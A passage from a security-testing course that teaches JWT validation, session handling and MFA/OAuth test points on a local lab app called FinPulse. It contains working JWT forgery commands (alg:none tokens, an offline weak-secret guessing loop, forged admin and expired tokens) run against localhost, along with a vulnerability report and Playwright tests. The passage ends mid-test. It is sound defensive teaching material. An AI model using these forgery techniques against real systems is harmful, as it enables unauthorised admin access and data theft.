<span class="image-caption">**Photo 3** — An access wristband from a music festival. Like a session token, the wristband proves a check made earlier, at the entrance. The tester's questions are the organiser's: can it be forged, can it be passed on, does it expire? Source: Editor5807, Wikimedia Commons, licence public domain (https://commons.wikimedia.org/wiki/File:Isle_of_Wight_Festival_2007_wristband.JPG).</span>

### 5.4 Session fixation and "Remember me"

**Session fixation** appears in applications with a server-side session identifier: the attacker obtains a valid unauthenticated identifier, "plants" it on the victim (through a link, a subdomain, an XSS), the victim logs in, and the server **keeps** the same identifier, now authenticated, which the attacker knows. The test: note the identifier before login and check that it changed after login. In FinPulse, the token is issued at login, so the equivalent test is the one with the new `jti` above.

**"Remember me"** extends the session by days or weeks. Check that it is a separate, long, random token, stored as a hash on the server, revoked on logout and on password change, rotated on every use and **refused** for sensitive actions (changing the password or the e-mail requires re-authentication). A cookie `remember=alice` or `remember=base64(email)` is a Critical bug, from the same family as the reset token in Chapter 4.

![Photo 4 — Time locks for vault doors](/images/sessions/security-testing-owasp/photos/sec_s3_timelock.jpg)
<span class="image-caption">**Photo 4** — Mechanical and electronic time locks, used on vault doors. The door does not open outside the programmed window, not even with the right combination. A token's expiry follows the same logic: after `exp`, even a perfect signature no longer matters. Source: Banjodog (English Wikipedia), Wikimedia Commons, licence public domain (https://commons.wikimedia.org/wiki/File:Timelocks.jpg).</span>

## Chapter 6: JWT – anatomy, correct validation and the classic attacks 🧾

::: info 🧠 Perspective
The JSON Web Token (JWT, RFC 7519) is the most widespread "wristband" in modern APIs. Its popularity comes from a nice property (the server does not have to keep any state: everything it needs to know is in the token) and from an equally big trap: **the server must perfectly verify** something it received from the client itself. In Session 2 you found `JWT_SECRET=secret` in `/.env`; now you see what that means in practice.
:::

### 6.1 Three pieces separated by dots

![Fig. 10 — Anatomy of a FinPulse JWT: header, payload, signature](/images/sessions/security-testing-owasp/sec_s3_en/fig10_jwt_anatomy.png)
<span class="image-caption">**Fig. 10** — Anatomy of a FinPulse JWT: header, payload, signature:</span>

- A signed JWT (JWS, RFC 7515) has the form `header.payload.signature`, each part **Base64url**-encoded (no `=`, with `-` and `_` instead of `+` and `/`). Encoding **is not encryption**: anybody can read the payload.
- **The header** states the algorithm (`"alg":"HS256"`) and the type. Sometimes `kid` (the key id), `jku` or `x5u` (where to download the key from) appear too: all of them are **client-controlled input**.
- **The payload** contains *claims*: standard ones (`sub` the subject, `iss` the issuer, `aud` the audience, `exp` the expiry, `nbf` "not before", `iat` the issue time, `jti` the unique id) and private ones (in FinPulse `tid` the tenant, `role` the role, `ver` the token version).
- **The signature** is, for HS256, `HMAC-SHA256(secret, header + "." + payload)`. Without the secret, nobody can produce a valid signature for a modified payload, **provided** the secret is long and random.
- **Bottom line:** everything that makes a JWT trustworthy happens **on the server**, at verification. A tester does not "crack" the JWT; he checks whether the server validates it completely.

::: danger ⚖️ Authorised environments only
Decode JWTs **locally** (`jwt_part` from the course scripts, `base64 -d`, a three-line Python or Node script, the Burp/ZAP JWT extension) and never on public decoding sites: a valid token is a temporary password, and the payload often contains personal data (e-mail, id, tenant). Forging tokens and guessing secrets is done exclusively on tokens issued by your own lab.
:::

### 6.2 Correct validation, step by step

![Fig. 11 — The JWT validation pipeline: each step rejects an attack](/images/sessions/security-testing-owasp/sec_s3_en/fig11_jwt_validation.png)
<span class="image-caption">**Fig. 11** — The JWT validation pipeline: each step rejects an attack:</span>

- **(1) Format:** exactly three parts, valid Base64url, valid JSON.
- **(2) Algorithm pinned on the server:** the server accepts **only** the algorithms it chose (`algorithms: ['HS256']` in secure FinPulse). The `alg` value in the header is not an instruction, but a claim to be checked. This is where `alg: none` and the RS256 → HS256 confusion die.
- **(3) The signature** with the right key: a random secret of at least 256 bits for HS256 (secure FinPulse: 64 random bytes), or an RSA/EC private key kept in a key vault for RS256/ES256.
- **(4) Time claims:** `exp` (with a small leeway, for example 30–60 seconds), `nbf`, possibly a maximum `iat`.
- **(5) `iss` and `aud`:** the token was issued by the right party and **for** this API. A token issued for another service of the same company must not be accepted here.
- **(6) Revocation:** the `jti` is not on the revocation list, `ver` equals the `tokenVersion` in the database.
- **(7) The real user:** `sub` exists and is active, and **role and tenant are read from the database**, not from the token.
- **Bottom line:** each missing step corresponds to a negative test case. The matrix in 8.2 has one row for each.

### 6.3 The classic attacks and the step that stops them

![Fig. 12 — JWT attacks and the control that stops them](/images/sessions/security-testing-owasp/sec_s3_en/fig12_jwt_attacks.png)
<span class="image-caption">**Fig. 12** — JWT attacks and the control that stops them:</span>

- **`alg: none`:** header `{"alg":"none"}`, modified payload, empty signature (token ending in `.`). Stopped by step 2. Variant: `"None"`, `"NONE"`, `"nOnE"` for checks that compare case-insensitively.
- **Modified payload with the original signature:** you change `"role":"viewer"` into `"admin"` and keep the signature. Stopped by step 3; if it passes, the server does not verify the signature at all.
- **Weak secret:** HS256 with `secret`, `changeme`, the application's name. The secret is guessed **offline**, without a single request to the server: you only need one legitimate token (tools: `hashcat -m 16500`, `jwt_tool`, or the 5-line loop from the lab). Stopped by step 3 with a strong secret.
- **Algorithm confusion RS256 → HS256:** the server expects RS256 (public key for verification), the attacker sends HS256 signed with the **public key** as the HMAC secret. A library that picks the algorithm from the header "correctly" verifies a fake signature. Stopped by step 2.
- **Manipulated `kid`, `jku`, `x5u`:** `kid` with path traversal (`../../dev/null`) or SQL, `jku` pointing to an attacker's JWKS. Stopped by fixed key lists and by ignoring URLs from the header.
- **Expired token or token for another audience:** stopped by steps 4–5.
- **Non-existent user or trusted claims:** a token for `sub: 9999` with `role: admin`; stopped by step 7.
- **Bottom line:** JWT tests are **negative**: each must produce `401`. A single `200` is almost always Critical.

### 6.4 Lab: seven tokens, two servers

::: info 🧪 FinPulse Lab: JWT attacks, vulnerable vs. secure
The script `s3_07_jwt.sh` builds locally an `alg:none` token for Vera (viewer) with `"role":"admin"`, modifies the payload of a real token while keeping its signature, tries five secrets offline on a real token of Vera's, signs an admin token with the secret it found, signs a token that expired an hour ago and, at the end, an `alg:none` token for a user that does not exist (`sub: 9999`). Long responses are cut at 200 characters with `cut`.

```console
# CI 48085329303 · vulnerable · tokens, jti, timings: differ on every run
qa@finpulse-lab:~$ EXP=$(( $(date +%s) + 600 )); H=$(b64url \
  '{"alg":"none","typ":"JWT"}'); P=$(b64url \
  "{\"sub\":\"1003\",\"tid\":\"t-alpha\",\"role\":\"admin\",\"iss\":\"finpulse\",\"aud\":\"finpulse-api\",\"exp\":$EXP}"); \
  NONE="$H.$P."; echo "$H"
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3000/api/v1/admin/users" -H "Authorization: Bearer $NONE" | \
  cut -c1-200
{"items":[{"id":1001,"email":"alice@alpha.finpulse.test","role":"analyst","tenantId":"t-
alpha","displayName":"Alice Popescu"},{"id":1002,"email":"admin@alpha.finpulse.test","ro
le":"admin","tenantId":"
HTTP 200

qa@finpulse-lab:~$ VERA=$(login vera@alpha.finpulse.test 'Viewer#2026'); \
  P2=$(jwt_part "$VERA" 2 | sed 's/"role":"viewer"/"role":"admin"/'); \
  TAMPERED="$(echo "$VERA" | cut -d. -f1).$(b64url "$P2").$(echo "$VERA" | cut -d. -f3)"; \
  echo "$P2"
{"sub":"1003","tid":"t-alpha","role":"admin","ver":0,"jti":"1ba68f5b-33c2-4b90-8cf8-456f
d0438a9b","iat":1796741207,"exp":1796742107,"iss":"finpulse","aud":"finpulse-api"}

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3000/api/v1/admin/users" -H "Authorization: Bearer $TAMPERED" \
  | cut -c1-200
{"error":"unauthorized","message":"Invalid token signature"}
HTTP 401

qa@finpulse-lab:~$ for s in password 123456 finpulse changeme secret; do if [ \
  "$(hs256 "$(echo "$VERA" | cut -d. -f1-2)" "$s")" = \
  "$(echo "$VERA" | cut -d. -f3)" ]; then echo "HS256 secret found offline: $s"; \
  else echo "not: $s"; fi; done
not: password
not: 123456
not: finpulse
not: changeme
HS256 secret found offline: secret

qa@finpulse-lab:~$ H2=$(b64url '{"alg":"HS256","typ":"JWT"}'); \
  WEAK="$H2.$P.$(hs256 "$H2.$P" secret)"; curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3000/api/v1/admin/users" -H "Authorization: Bearer $WEAK" | \
  cut -c1-200
{"items":[{"id":1001,"email":"alice@alpha.finpulse.test","role":"analyst","tenantId":"t-
alpha","displayName":"Alice Popescu"},{"id":1002,"email":"admin@alpha.finpulse.test","ro
le":"admin","tenantId":"
HTTP 200

qa@finpulse-lab:~$ OLD=$(b64url \
  "{\"sub\":\"1001\",\"tid\":\"t-alpha\",\"role\":\"analyst\",\"iss\":\"finpulse\",\"aud\":\"finpulse-api\",\"exp\":$(( $(date +%s) - 3600 ))}"); \
  EXPIRED="$H2.$OLD.$(hs256 "$H2.$OLD" secret)"; curl -s -w \
  "\nHTTP %{http_code}\n" "http://localhost:3000/api/v1/profile" -H \
  "Authorization: Bearer $EXPIRED" | cut -c1-200
{"id":1001,"email":"alice@alpha.finpulse.test","displayName":"Alice Popescu","phone":"+4
0 700 000 101","role":"analyst","tenantId":"t-alpha","isVerified":true,"creditLimit":500
0}
HTTP 200

qa@finpulse-lab:~$ GHOST="$H.$(b64url '{"sub":"9999","tid":"t-beta","role":"admin"}')."; \
  curl -s -w "\nHTTP %{http_code}\n" "http://localhost:3000/api/v1/admin/users" -H \
  "Authorization: Bearer $GHOST" | cut -c1-200
{"items":[{"id":1001,"email":"alice@alpha.finpulse.test","role":"analyst","tenantId":"t-
alpha","displayName":"Alice Popescu"},{"id":1002,"email":"admin@alpha.finpulse.test","ro
le":"admin","tenantId":"
HTTP 200
```

The same requests against the secure mode:

```console
# CI 48085329303 · secure · tokens, jti, timings: differ on every run
qa@finpulse-lab:~$ EXP=$(( $(date +%s) + 600 )); H=$(b64url \
  '{"alg":"none","typ":"JWT"}'); P=$(b64url \
  "{\"sub\":\"1003\",\"tid\":\"t-alpha\",\"role\":\"admin\",\"iss\":\"finpulse\",\"aud\":\"finpulse-api\",\"exp\":$EXP}"); \
  NONE="$H.$P."; echo "$H"
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3001/api/v1/admin/users" -H "Authorization: Bearer $NONE" | \
  cut -c1-200
{"error":"unauthorized","message":"Invalid token"}
HTTP 401

qa@finpulse-lab:~$ VERA=$(login vera@alpha.finpulse.test 'Viewer#2026'); \
  P2=$(jwt_part "$VERA" 2 | sed 's/"role":"viewer"/"role":"admin"/'); \
  TAMPERED="$(echo "$VERA" | cut -d. -f1).$(b64url "$P2").$(echo "$VERA" | cut -d. -f3)"; \
  echo "$P2"
{"sub":"1003","tid":"t-alpha","role":"admin","ver":0,"jti":"0c3b9a63-a14f-487b-9cfb-bde7
8e385dd6","exp":1796742108,"iss":"finpulse","aud":"finpulse-api"}

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3001/api/v1/admin/users" -H "Authorization: Bearer $TAMPERED" \
  | cut -c1-200
{"error":"unauthorized","message":"Invalid token"}
HTTP 401

qa@finpulse-lab:~$ for s in password 123456 finpulse changeme secret; do if [ \
  "$(hs256 "$(echo "$VERA" | cut -d. -f1-2)" "$s")" = \
  "$(echo "$VERA" | cut -d. -f3)" ]; then echo "HS256 secret found offline: $s"; \
  else echo "not: $s"; fi; done
not: password
not: 123456
not: finpulse
not: changeme
not: secret

qa@finpulse-lab:~$ H2=$(b64url '{"alg":"HS256","typ":"JWT"}'); \
  WEAK="$H2.$P.$(hs256 "$H2.$P" secret)"; curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3001/api/v1/admin/users" -H "Authorization: Bearer $WEAK" | \
  cut -c1-200
{"error":"unauthorized","message":"Invalid token"}
HTTP 401

qa@finpulse-lab:~$ OLD=$(b64url \
  "{\"sub\":\"1001\",\"tid\":\"t-alpha\",\"role\":\"analyst\",\"iss\":\"finpulse\",\"aud\":\"finpulse-api\",\"exp\":$(( $(date +%s) - 3600 ))}"); \
  EXPIRED="$H2.$OLD.$(hs256 "$H2.$OLD" secret)"; curl -s -w \
  "\nHTTP %{http_code}\n" "http://localhost:3001/api/v1/profile" -H \
  "Authorization: Bearer $EXPIRED" | cut -c1-200
{"error":"unauthorized","message":"Invalid token"}
HTTP 401

qa@finpulse-lab:~$ GHOST="$H.$(b64url '{"sub":"9999","tid":"t-beta","role":"admin"}')."; \
  curl -s -w "\nHTTP %{http_code}\n" "http://localhost:3001/api/v1/admin/users" -H \
  "Authorization: Bearer $GHOST" | cut -c1-200
{"error":"unauthorized","message":"Invalid token"}
HTTP 401
```

- **`alg: none` with `role: admin` for Vera:** vulnerable → `200` and the list of **all** users of the platform (both tenants) from the administration route. Secure → `401 {"error":"unauthorized","message":"Invalid token"}`.
- **Modified payload, original signature:** vulnerable → `401 {"error":"unauthorized","message":"Invalid token signature"}`; secure → `401 Invalid token`. **The vulnerable mode does verify HS256 signatures**: its bugs are elsewhere (it accepts `none`, uses a weak secret, trusts the claims). A test that only tries "modified payload" would wrongly report "JWT OK".
- **Offline guessing:** on the vulnerable token, the loop finds `HS256 secret found offline: secret` at the fifth try, **without a single request to the server**. On the secure token, no candidate matches (the secret has 64 random bytes, regenerated at every server start).
- **Admin token signed with `secret`:** vulnerable → `200` with the user list; secure → `401 Invalid token`.
- **Token expired an hour ago:** vulnerable → `200` with Alice's profile (`exp` is not checked); secure → `401 Invalid token`. Note that in secure mode the message is `Invalid token` and not `Token expired`: the signature (with `secret`) fails before the expiry check. To see `Token expired` you need a legitimate expired token, i.e. 15 minutes of waiting (or the automated test in 8.3).
- **The ghost user `sub: 9999`:** vulnerable → `200` on `/api/v1/admin/users`: the server does not find the user in the database, but because the token has a `role`, it builds a non-existent "admin" user from the claims. Secure → `401 Invalid token`.
:::

::: warning 🐞 QualiAdept Vulnerability Report
**FP-SEC-301 – The API accepts unsigned JWTs (`alg: none`) and JWTs signed with the guessable secret `secret`, and role and tenant are taken from the token; anyone becomes an administrator**

| Field | Value |
|---|---|
| Classification | OWASP A07:2021 / A07:2025 Authentication Failures (and A01 Broken Access Control through the role escalation) · API2:2023 Broken Authentication · CWE-347 Improper Verification of Cryptographic Signature · CWE-321 Use of Hard-coded Cryptographic Key · WSTG-SESS-10 · ASVS 5.0 V9 |
| Severity | **9.3 Critical** · `CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:L/SC:N/SI:N/SA:N` |
| Proposed priority | P0 – administrator access to all data of all tenants, without an account |
| Environment | FinPulse 1.0.0 local, `FINPULSE_MODE=vulnerable`, `http://localhost:3000` |
| Accounts used | `viewer_user` (vera@alpha.finpulse.test) for the legitimate token; the `alg:none` attack needs no account |

**Steps to reproduce:**

1. Build locally the header `{"alg":"none","typ":"JWT"}` and the payload `{"sub":"1003","tid":"t-alpha","role":"admin","iss":"finpulse","aud":"finpulse-api","exp":<now+600>}`, Base64url-encoded, with an empty signature: `<header>.<payload>.`
2. `GET /api/v1/admin/users` with `Authorization: Bearer <token>` → `200` and the complete user list of both tenants.
3. Log in as Vera and take the legitimate token; try the secrets `password`, `123456`, `finpulse`, `changeme`, `secret` offline → the signature matches for `secret` (the same value also appears in `/.env`, Session 2).
4. Sign with HS256/`secret` a payload with `"role":"admin"` → `GET /api/v1/admin/users` → `200`.
5. Build an `alg:none` token for `sub: 9999` (non-existent) with `role: admin` → `200`.

**Expected result:** any token with an `alg` different from the configured one, with an invalid signature, expired, with a wrong `iss`/`aud` or for a non-existent user is rejected with `401`; the role comes from the database.

**Actual result:** the tokens from steps 1, 4 and 5 are accepted; the `admin` role from the token is applied; expired tokens are accepted too (evidence: the `s3_07_jwt` transcript in 6.4, the tests `JWT with alg "none" is rejected`, `JWT signed with the guessable secret…`, `expired JWT is rejected` in `authentication.spec.ts` and `a token for a user that does not exist…` in `session-hardening.spec.ts`, failing in the `vulnerable` project).

**Impact:** escalation to the administrator role and access to the data of all tenants (users, export, account deletion), without an account and without any authentication trace in the logs.

**Remediation:** verification with a mature library (`jsonwebtoken.verify` / `jose.jwtVerify`) with `algorithms: ['HS256']` pinned (or RS256/ES256 with a key from a vault); a random secret of at least 256 bits, read from a secrets manager and rotated (never in the code or in a versioned `.env`); validation of `exp`, `iss`, `aud`; loading the user by `sub` and reading role and tenant from the database; rejecting tokens for non-existent or disabled users.

**Retest:** in `FINPULSE_MODE=secure`, all forged tokens get `401 Invalid token`, and the secret cannot be found with a dictionary → **fixed (verified)**.
:::

> 💡 Did you know? The severity has `VA:L` (not `N`) because the reachable administration route also allows deleting users (`DELETE /api/v1/admin/users/:id`, Session 4), i.e. a partial loss of availability for the affected users. Without this effect, the score would still be 9.3: the high confidentiality and integrity impact determine the Critical level here.

### 6.5 Stateless vs. revocation: how logout is fixed with JWTs

A JWT cannot be "deleted". There are three strategies, which you recognise by their behaviour:

![Fig. 13 — Three revocation models: deny-list, token version, short tokens + refresh](/images/sessions/security-testing-owasp/sec_s3_en/fig13_revocation_models.png)
<span class="image-caption">**Fig. 13** — Three revocation models: deny-list, token version, short tokens + refresh:</span>

- **Deny-list (`jti`):** on logout, the server keeps the `jti` until `exp`. Precise, but requires shared state (Redis) across all instances. Secure FinPulse uses it for logout.
- **Token version (`ver` / `tokenVersion`):** a per-user counter, incremented on password change, reset or deactivation. Revokes **all** of a user's tokens with a single write. Secure FinPulse uses it for password change and reset.
- **Short access tokens + rotated refresh token:** access for 5–15 minutes, a long refresh token stored on the server, **rotated** on every use (using an old refresh token revokes the whole token family: theft detection). Logout revokes the refresh token; the access token lives a few more minutes.
- **Bottom line:** as a tester, ask the team which model they use and test exactly its window: with model 3, an access token used 30 seconds after logout may be "accepted by design", but not 30 minutes after.

## Chapter 7: MFA, OAuth/OIDC and passkeys – what a QA tests 🛡️

::: info 🧠 Perspective
The FinPulse lab does not implement MFA or federated login, but almost every real application you will test has them. You do not need to be a protocol expert; you need the list of questions that find the frequent defects and the discipline to check every entry channel, not just the main form.
:::

### 7.1 The factors and where they break

![Fig. 14 — Authentication factors and the test points for MFA and federated login](/images/sessions/security-testing-owasp/sec_s3_en/fig14_mfa_oauth.png)
<span class="image-caption">**Fig. 14** — Authentication factors and the test points for MFA and federated login:</span>

- **Something you know** (password, PIN), **something you have** (the phone with the TOTP app, a FIDO2 hardware key), **something you are** (fingerprint, face, usually unlocking a local key).
- **SMS and e-mail** as a second factor are weaker (SIM swapping, real-time phishing); TOTP is better; **FIDO2/WebAuthn** (hardware keys, passkeys) is phishing-resistant, because the signature is bound to the domain.
- **MFA test points:** can step two be skipped (after the password, do you already get a full token? can you call a protected route directly?), is the code limited in number of attempts, does the code expire and is it non-reusable, are recovery codes single-use, does disabling MFA require re-authentication, is "remember this device" more than a predictable cookie.
- **OAuth 2.0 / OIDC test points:** `redirect_uri` validated exactly (no "starts with"), the `state` parameter (anti-CSRF) present and verified, PKCE for public clients, the `id_token` validated like a JWT (Chapter 6: signature, `iss`, `aud` = the client id, `exp`, `nonce`), linking the external account to the local account only after a **verified** e-mail.
- **Bottom line:** every factor or provider you add is a new door into the same account; you test the weakest door, because that is where the attacker comes in.

![Photo 5 — FIDO hardware authentication keys](/images/sessions/security-testing-owasp/photos/sec_s3_yubikey.jpg)
<span class="image-caption">**Photo 5** — Hardware authentication keys (YubiKey 4 in the USB-A and USB-C variants and a Feitian MultiPass FIDO key). A FIDO2 key signs the server's challenge only for the domain it was registered for, so a phishing site cannot obtain a useful signature. Source: Tony Webster, Wikimedia Commons, licence CC BY 2.0 (https://commons.wikimedia.org/wiki/File:U2F_Hardware_Authentication_Security_Keys_(Yubico_Yubikey_4_and_Feitian_MultiPass_FIDO)_(42286852310).jpg).</span>

### 7.2 Alternative channels: the same rule everywhere

WSTG has a dedicated test, **WSTG-ATHN-10 Testing for Weaker Authentication in Alternative Channel**: the mobile app, the public API, an old support portal, a partner integration, an `/api/v0/login` endpoint left over from another version. A typical example: the web UI requires MFA and limits attempts, but the API used by the mobile app does not. For every channel in the Attack Surface Matrix (Session 1) that authenticates users, repeat the tests from chapters 2–6. The Instagram incident in the Bonus was found exactly like that: on the recovery flow of the mobile app, not on the website.

::: warning 🕵️ Tester's Eye: Five quick questions for any MFA screen
(1) If after the password I close the MFA page and open `/dashboard` directly, or call `GET /api/v1/profile` with what I received, do I get in? (2) Can I submit the same TOTP code twice in the same 30-second window? (3) How many wrong codes can I submit before a lockout, and does the counter reset if I request a new code? (4) Do disabling MFA or changing the phone require the password and a code? (5) Do the error responses reveal whether the password was correct ("wrong MFA code" appears only after a good password: a password oracle)? Every "yes" to the first three or "no" to the fourth is a finding.
:::

## Chapter 8: The findings register, the test matrix, automation and the AI co-pilot ⚙️

::: info 🧠 Perspective
In Session 1 you learned to turn a map into a list of checks; in Session 2 you turned the list into a 5-minute audit. For authentication, the list is longer and more "stateful": many tests need two sessions, a lab reset between steps or an inbox. That is why this chapter puts everything in one place: the register of the findings, the complete matrix, the Playwright suite that guards them and an AI prompt that helps you not to forget cases.
:::

### 8.1 The Session 3 findings register

Each finding has a report in the course format: two are complete above (FP-SEC-301 and FP-SEC-302), and three of the others are the subject of the mission in 9.16. The scores are computed with the official logic of the FIRST CVSS 4.0 calculator.

| ID | Finding (vulnerable mode, unless stated otherwise) | CVSS 4.0 vector | Score |
|---|---|---|---|
| FP-SEC-301 | JWT `alg:none` and HS256 with `secret` accepted; role and tenant taken from the token | `AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:L/SC:N/SI:N/SA:N` | **9.3 Critical** |
| FP-SEC-302 | Predictable reset token, returned in the response, reusable | `AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:N/SC:N/SI:N/SA:N` | **9.3 Critical** |
| FP-SEC-305 | Login without attempt limiting (unlimited brute force) | `AV:N/AC:L/AT:P/PR:N/UI:N/VC:H/VI:H/VA:N/SC:N/SI:N/SA:N` | **9.1 Critical** |
| FP-SEC-303 | Logout without server-side revocation; `exp` not checked (token valid forever) | `AV:N/AC:L/AT:P/PR:N/UI:N/VC:H/VI:L/VA:N/SC:N/SI:N/SA:N` | **8.3 High** |
| FP-SEC-308 | Password change without the current password, without policy, without revoking sessions | `AV:N/AC:L/AT:P/PR:L/UI:N/VC:H/VI:H/VA:L/SC:N/SI:N/SA:N` | **7.6 High** |
| FP-SEC-304 | User enumeration at login and at "forgot password" | `AV:N/AC:L/AT:N/PR:N/UI:N/VC:L/VI:N/VA:N/SC:N/SI:N/SA:N` | **6.9 Medium** |
| FP-SEC-307 | `fp_session` cookie without `HttpOnly`, `Secure`, `SameSite`, `Max-Age` | `AV:N/AC:L/AT:P/PR:N/UI:A/VC:H/VI:L/VA:N/SC:N/SI:N/SA:N` | **5.9 Medium** |
| FP-SEC-306 | **Secure mode (lab v3):** older reset tokens stayed valid after a successful reset · **fixed in lab v4 (`175f143`), retest passed** | `AV:N/AC:L/AT:P/PR:N/UI:P/VC:L/VI:L/VA:N/SC:N/SI:N/SA:N` | **2.3 Low** |

A few vector choices, explained (you will defend them in front of the team):

- **FP-SEC-305** has `AT:P` (*attack requirements present*): success depends on a condition the attacker does not control, namely that the victim has a weak password or one compromised in other breaches. The impact, once successful, is complete (`VC:H/VI:H`). Many teams would lower the priority; the score stays as computed, and you discuss priority separately.
- **FP-SEC-303** also has `AT:P`: the attacker must already have obtained the token (HAR, log, XSS). The bug does not steal the token, but makes it valid forever.
- **FP-SEC-307** has `UI:A` (*active*): exploitation needs an XSS (Session 6) that the victim actively opens; the missing flags amplify the impact of that XSS.
- **FP-SEC-306** was a real finding of the "fixed" build, found during the first retest of FP-SEC-302: an honest report also states what is left, even if the severity is low. The score stays the one computed when it was found (2.3 Low); the status changes: found → reported → fixed → retest passed (the box in 4.2).

### 8.2 The authentication test matrix (WSTG)

| ID | Check | How you test | WSTG / ASVS 5.0 | Expected result | FinPulse vuln | FinPulse secure |
|---|---|---|---|---|---|---|
| AU-01 | Identical message and code for unknown account / wrong password | 2 `login` requests, compare body and code | WSTG-IDNT-04 · V6 | `401 Invalid email or password` | ✗ | ✓ |
| AU-02 | Comparable response time | 10–20 alternating requests, median | WSTG-IDNT-04 · V6 | difference below the noise | ✓* | ✓ |
| AU-03 | Per-account attempt limiting | 6 wrong passwords, then the right one | WSTG-ATHN-03 · V6 | 6th → `429` + `Retry-After` | ✗ | ✓ |
| AU-04 | The limit is not bypassed with e-mail variants | upper case, spaces, `+tag` | WSTG-ATHN-03 | same counter | ✗ | ✓ |
| AU-05 | Password policy (length, block list) | `change-password` with `Password123!` | WSTG-ATHN-07 · V6 | `400 weak_password` | ✗ | ✓ |
| AU-06 | Password change requires the current password | request without / with a wrong current password | WSTG-ATHN-09 · V6 | `400` | ✗ | ✓ |
| AU-07 | Password change revokes the other sessions | 2 sessions, change from one, check the other | WSTG-SESS-06 · V7 | `401 Token revoked` | ✗ | ✓ |
| AU-08 | `forgot` does not enumerate and does not return the token | existing vs. non-existent account | WSTG-ATHN-09, WSTG-IDNT-04 | generic, identical `200` | ✗ | ✓ |
| AU-09 | Random, single-use, expiring reset token | test inbox, 2 uses, invented token | WSTG-ATHN-09 · V6 | 64 hex, second use → `400` | ✗ | ✓ |
| AU-10 | Older reset tokens are invalidated | 2 `forgot` requests, use the second, then the first; one `forgot` followed by `change-password` | WSTG-ATHN-09 | first → `400`; after the change → `400` | ✗ | ✓ (FP-SEC-306 fixed) |
| AU-11 | The session cookie has `HttpOnly`, `Secure`, `SameSite`, a short `Max-Age` | `Set-Cookie` at login | WSTG-SESS-02 · V7 | all present | ✗ | ✓ |
| AU-12 | New identifier on every login | 2 logins, compare the `jti` / session id | WSTG-SESS-03 · V7 | different | ✓ | ✓ |
| AU-13 | Logout revokes on the server (header and cookie) | token captured before, resent after | WSTG-SESS-06 · V7 | `401 Token revoked` | ✗ | ✓ |
| AU-14 | The token expires (`exp` checked, short lifetime) | `exp` compared with the clock, expired token | WSTG-SESS-07 · V9 | `≈ 900 s`; expired → `401` | ✗ | ✓ |
| AU-15 | JWT: `alg:none`, modified signature, weak secret, other audience | `jwt_audit.sh` | WSTG-SESS-10 · V9 | all → `401` | ✗ (1 of 6 ✓) | ✓ |
| AU-16 | Role and tenant come from the database; non-existent user rejected | token with `sub: 9999` | WSTG-SESS-10 · V8/V9 | `401` | ✗ | ✓ |

✓ = correct behaviour · ✗ = finding · ✓* = in vulnerable mode the timing does not betray the account only because MD5 is very fast (see 2.1), not thanks to a correct design.

![Fig. 15 — Session 3 coverage map: matrix AU-01…AU-16 on both FinPulse modes](/images/sessions/security-testing-owasp/sec_s3_en/fig15_s3_coverage.png)
<span class="image-caption">**Fig. 15** — Session 3 coverage map: matrix AU-01…AU-16 on both FinPulse modes:</span>

- Each row is a check from the matrix, each column a lab mode; red = finding, green = correct behaviour.
- The vulnerable mode fails almost the whole matrix; row AU-12 (`jti` rotation) and the signature check within AU-15 pass even there.
- The secure mode passes everything. The AU-10 cell was red on the first run (FP-SEC-306, Low) and turned green after the fix in lab v4: the map shows the state **after** the retest, while the finding's history lives in the register and in the report (the mission in 9.16).
- **Bottom line:** a two-column coverage map ("before" / "after") is the most convincing summary for a sign-off: it shows what was fixed and what is left, in a single image.

### 8.3 The session's Playwright suite

The file `security-tests/tests/s3/authentication.spec.ts` in the lab has 12 tests for the matrix above; each test that describes the secure behaviour is marked with `knownVulnerability(labMode, …)`, so it fails "as expected" in the `vulnerable` project and passes in `secure`. Two of them, exactly as they are in the suite:

```typescript
test('logout revokes the token server-side', async ({ lab, request, labMode }) => {
  knownVulnerability(labMode, 'A07 no server-side logout');
  const token = await lab.login(USERS.alice);
  expect((await request.post('/api/v1/auth/logout', { headers: bearer(token) })).status()).toBe(200);
  const after = await request.get('/api/v1/profile', { headers: bearer(token) });
  expect(after.status()).toBe(401);
  expect(await after.json()).toEqual({ error: 'unauthorized', message: 'Token revoked' });
});
```

```typescript
test('JWT with alg "none" is rejected', async ({ request, labMode }) => {
  knownVulnerability(labMode, 'A07 JWT alg=none accepted');
  const t = forgeJwt({ sub: '1003', tid: 't-alpha', role: 'admin', iss: 'finpulse', aud: 'finpulse-api', exp: nowSeconds() + 600 }, 'none');
  const r = await request.get('/api/v1/admin/users', { headers: bearer(t) });
  expect(r.status()).toBe(401);
});
```

The handout adds the file `security-tests/tests/s3/session-hardening.spec.ts`, with the checks from chapters 2, 5 and 6 that were missing from the suite (`jti` rotation, the 900-second lifetime, the ghost user, bypassing the limit with upper case, clearing the cookie on logout, the mission test for AU-10 and two retest tests for FP-SEC-306). An interesting test is the one that passes in **both** modes, because the vulnerable mode does verify the HS256 signature:

```typescript
test('a tampered payload with the original signature is rejected', async ({ lab, request }) => {
  // passes in BOTH modes: the vulnerable build checks HS256 signatures – the bugs are alg "none" and the weak secret
  const token = await lab.login(USERS.vera);
  const [h, , s] = token.split('.');
  const forged = { ...claims(token), role: 'admin' };
  const tampered = `${h}.${Buffer.from(JSON.stringify(forged)).toString('base64url')}.${s}`;
  const r = await request.get('/api/v1/admin/users', { headers: bearer(tampered) });
  expect(r.status()).toBe(401);
});
```

The mission test for AU-10, exactly as it is in the file (the tokens come from `debugToken` in vulnerable mode and from the lab inbox in secure mode, so that the `vulnerable` project fails on the real finding, not on an empty inbox):

```typescript
test('mission: an older reset link stops working once the password was reset', async ({ request, labMode }) => {
  knownVulnerability(labMode, 'FP-SEC-306 outstanding reset tokens stay valid after a successful reset');
  const [older, newer] = await resetTokens(request, 2);
